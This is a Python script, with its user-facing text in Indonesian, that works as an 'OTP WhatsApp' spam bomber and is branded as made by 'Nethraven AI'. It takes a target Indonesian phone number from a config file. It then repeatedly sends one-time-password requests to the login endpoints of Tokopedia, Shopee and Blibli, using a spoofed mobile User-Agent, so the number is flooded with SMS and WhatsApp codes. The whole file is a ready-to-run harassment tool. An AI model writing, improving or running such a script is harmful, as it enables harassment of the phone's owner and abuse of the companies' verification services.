#!/usr/bin/env python3
# ╔══════════════════════════════════════╗
# ║      RANSVELT OTP WHATSAPP v1.0      ║
# ║       Developer: Nethraven AI        ║
# ╚══════════════════════════════════════╝

import requests
import json
import time
import random
import sys
from colorama import Fore, Style, init

init(autoreset=True)

# ================== LOAD CONFIG ==================
try:
    with open("config.json") as f:
        config = json.load(f)
except FileNotFoundError:
    print(Fore.RED + "[!] config.json tidak ditemukan!")
    sys.exit(1)

TARGET  = config.get("target", "")
JUMLAH  = int(config.get("jumlah_spam", 10))
DELAY   = int(config.get("delay", 3))
MODE    = config.get("mode", "random")

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Content-Type": "application/json"
}

# ================== DAFTAR API OTP ==================
def api_tokopedia(no):
    url = "https://www.tokopedia.com/handset/api/v2/otp/request"
    payload = {"phone": no, "channel": "sms"}
    return requests.post(url, json=payload, headers=HEADERS, timeout=10).status_code == 200

def api_shopee(no):
    url = "https://shopee.co.id/api/v4/account/login_by_phone_or_email/send_otp"
    payload = {"phone": no, "type": "whatsapp", "scenario": "login_by_whatsapp"}
    return requests.post(url, json=payload, headers=HEADERS, timeout=10).status_code == 200

def api_blibli(no):
    url = "https://www.blibli.com/backend/_generate-login-otp"
    payload = {"msisdn": no, "reqType": "REGISTRATION"}
    return requests.post(url, data=payload, headers=HEADERS, timeout=10).status_code == 200

API_LIST = {
    "tokopedia": api_tokopedia,
    "shopee":    api_shopee,
    "blibli":    api_blibli
}

# ================== BANNER ==================
def banner():
    print(Fore.CYAN + Style.BRIGHT + """
╔═══════════════════════════════════════╗
║   ⚡ RANSVELT OTP WHATSAPP ⚡ v1.0     ║
║        Powered by Nethraven AI        ║
╚═══════════════════════════════════════╝
""")

# ================== VALIDASI NOMOR ==================
def validasi_no(no):
    if not no.startswith("62"):
        return False
    if not no.isdigit():
        return False
    return True

# ================== PROSES ==================
def main():
    banner()

    if not validasi_no(TARGET):
        print(Fore.RED + "[!] Format nomor salah! Gunakan format 62xxx (contoh: 628123456789)")
        sys.exit(1)

    pilihan_api = list(API_LIST.values()) if MODE == "all" else None

    print(Fore.YELLOW + f"[*] Target : {TARGET}")
    print(Fore.YELLOW + f"[*] Mode   : {MODE.upper()}")
    print(Fore.YELLOW + f"[*] Jumlah : {JUMLAH}x")
    print(Fore.YELLOW + f"[*] Delay  : {DELAY}s\n")
    print(Fore.CYAN + "-" * 45)

    sukses, gagal = 0, 0
    for i in range(1, JUMLAH + 1):
        if MODE == "all":
            apis = pilihan_api
        else:
            apis = [random.choice(list(API_LIST.values()))]

        for api in apis:
            try:
                if api(TARGET):
                    sukses += 1
                    print(Fore.GREEN + f"[{i}/{JUMLAH}] ✅ Terkirim via {api.__name__}")
                else:
                    gagal += 1
                    print(Fore.RED + f"[{i}/{JUMLAH}] ❌ Gagal ({api.__name__})")
            except Exception as e:
                gagal += 1
                print(Fore.RED + f"[{i}/{JUMLAH}] ❌ Error ({api.__name__}): {e}")

        time.sleep(DELAY)

    print(Fore.CYAN + "-" * 45)
    print(Fore.GREEN + Style.BRIGHT + f"\n[✓] SELESAI → Sukses: {sukses} | Gagal: {gagal}\n")

if __name__ == "__main__":
    main()
